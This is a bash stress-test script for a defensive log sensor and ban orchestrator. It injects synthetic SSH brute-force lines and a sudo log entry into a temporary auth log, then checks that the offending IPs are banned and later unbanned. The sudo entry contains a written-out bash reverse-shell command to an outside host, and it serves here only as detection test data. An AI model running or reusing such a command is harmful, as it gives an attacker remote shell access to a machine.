#!/usr/bin/env bash
set -euo pipefail

export PATH="$HOME/.cargo/bin:/usr/local/bin:/usr/local/go/bin:$PATH"
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"

TTL_SEC=15
MOCK_FLAG="--mock-llm"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --ttl)
      TTL_SEC="${2:?missing value for --ttl}"
      shift 2
      ;;
    --live-llm)
      MOCK_FLAG=""
      shift
      ;;
    *)
      echo "Usage: $0 [--ttl <seconds>] [--live-llm]" >&2
      exit 2
      ;;
  esac
done

SOCK="/tmp/sentinel-stress.sock"
DB="/tmp/sentinel_stress.db"
AUTH_LOG="/tmp/fake_auth.log"
BAN_STATE="/tmp/sentinel_stress_bans.json"
METRICS_ADDR="127.0.0.1:9109"
ORCH_LOG="/tmp/sentinel_stress_orch.log"
SENS_LOG="/tmp/sentinel_stress_sens.log"

AGENT_BIN="${ROOT_DIR}/go-orchestrator/bin/sentinel-agent"
SENSOR_BIN="${ROOT_DIR}/rust-sensor/target/release/sentinel-sensor"

if [[ ! -x "$AGENT_BIN" ]]; then
  echo "[BUILD] Building go-orchestrator..."
  (cd "${ROOT_DIR}/go-orchestrator" && go build -o bin/sentinel-agent ./cmd/agent)
fi
if [[ ! -x "$SENSOR_BIN" ]]; then
  echo "[BUILD] Building rust-sensor..."
  (cd "${ROOT_DIR}/rust-sensor" && cargo build --release)
fi

rm -f "$SOCK" "$DB" "${DB}-wal" "${DB}-shm" "$AUTH_LOG" "$BAN_STATE" "${BAN_STATE}.tmp" "$ORCH_LOG" "$SENS_LOG"
: > "$AUTH_LOG"

ORCH_PID=""
SENS_PID=""
cleanup() {
  if [[ -n "$SENS_PID" ]] && kill -0 "$SENS_PID" >/dev/null 2>&1; then
    kill "$SENS_PID" >/dev/null 2>&1 || true
    wait "$SENS_PID" >/dev/null 2>&1 || true
  fi
  if [[ -n "$ORCH_PID" ]] && kill -0 "$ORCH_PID" >/dev/null 2>&1; then
    kill "$ORCH_PID" >/dev/null 2>&1 || true
    wait "$ORCH_PID" >/dev/null 2>&1 || true
  fi
  rm -f "$SOCK" "$DB" "${DB}-wal" "${DB}-shm" "$AUTH_LOG" "$BAN_STATE" "${BAN_STATE}.tmp" "$ORCH_LOG" "$SENS_LOG"
}
trap cleanup EXIT INT TERM

echo "[1/6] Starting go-orchestrator (metrics=${METRICS_ADDR}, mock=${MOCK_FLAG:-false})..."
"$AGENT_BIN" \
  --socket "$SOCK" \
  --db "$DB" \
  --metrics-addr "$METRICS_ADDR" \
  --dry-run=true \
  ${MOCK_FLAG} >"$ORCH_LOG" 2>&1 &
ORCH_PID=$!

for _ in $(seq 1 50); do
  if [[ -S "$SOCK" ]] && curl -sf "http://${METRICS_ADDR}/healthz" >/dev/null 2>&1; then
    break
  fi
  sleep 0.1
done

if [[ ! -S "$SOCK" ]]; then
  echo "[ERROR] Orchestrator socket not ready at ${SOCK}" >&2
  cat "$ORCH_LOG" >&2 || true
  exit 1
fi

echo "[2/6] Starting rust-sensor live tailer (ttl=${TTL_SEC}s)..."
"$SENSOR_BIN" \
  --socket "$SOCK" \
  --tail-file "$AUTH_LOG" \
  --ban-ttl-sec "$TTL_SEC" \
  --ban-state "$BAN_STATE" >"$SENS_LOG" 2>&1 &
SENS_PID=$!

for _ in $(seq 1 50); do
  if grep -q "Source: auth_log" "$SENS_LOG" 2>/dev/null; then
    break
  fi
  sleep 0.1
done
sleep 0.2

echo "[3/6] Injecting CRON noise, 12x SSH brute-force, and sudo reverse shell..."
echo "Dec  7 20:45:01 macbook CRON[1024]: (root) CMD (cd / && run-parts --report /etc/cron.hourly)" >> "$AUTH_LOG"
for i in $(seq 1 12); do
  echo "Dec  7 20:45:02 macbook sshd[4100]: Failed password for invalid user admin from 185.220.101.42 port $((55120 + i)) ssh2" >> "$AUTH_LOG"
done
echo "Dec  7 20:45:04 macbook sudo: www-data : TTY=pts/0 ; PWD=/var/www ; USER=root ; COMMAND=/bin/bash -i >& /dev/tcp/45.142.212.61/4444 0>&1" >> "$AUTH_LOG"

if [[ -z "$MOCK_FLAG" ]]; then
  echo "      Waiting for live Ollama inference..."
  for _ in $(seq 1 180); do
    if grep -q "185.220.101.42" "$BAN_STATE" 2>/dev/null && grep -q "45.142.212.61" "$BAN_STATE" 2>/dev/null; then
      break
    fi
    sleep 1
  done
else
  for _ in $(seq 1 30); do
    if grep -q "185.220.101.42" "$BAN_STATE" 2>/dev/null && grep -q "45.142.212.61" "$BAN_STATE" 2>/dev/null; then
      break
    fi
    sleep 0.1
  done
fi

echo ""
echo "[4/6] Live telemetry BEFORE TTL expiry:"
echo "--- /healthz ---"
curl -s "http://${METRICS_ADDR}/healthz"
echo ""
echo "--- /metrics ---"
curl -s "http://${METRICS_ADDR}/metrics"
echo "--- Active Bans (${BAN_STATE}) ---"
cat "$BAN_STATE" 2>/dev/null || echo "[]"
echo ""
echo "--- SQLite Audit Summary ---"
"$AGENT_BIN" audit summary --db "$DB"
echo "--- SQLite Repeat Offenders ---"
"$AGENT_BIN" audit repeat-offenders --db "$DB"

WAIT_UNBAN=$((TTL_SEC + 2))
echo ""
echo "[5/6] Waiting ${WAIT_UNBAN}s for automatic TTL Unban..."
sleep "$WAIT_UNBAN"

echo "--- Active Bans AFTER TTL (${BAN_STATE}) ---"
cat "$BAN_STATE" 2>/dev/null || echo "[]"
echo ""
echo "--- Sensor Log (Fast-Path + Unban) ---"
cat "$SENS_LOG"

echo ""
echo "[6/6] Stopping services and cleaning up temporary state..."
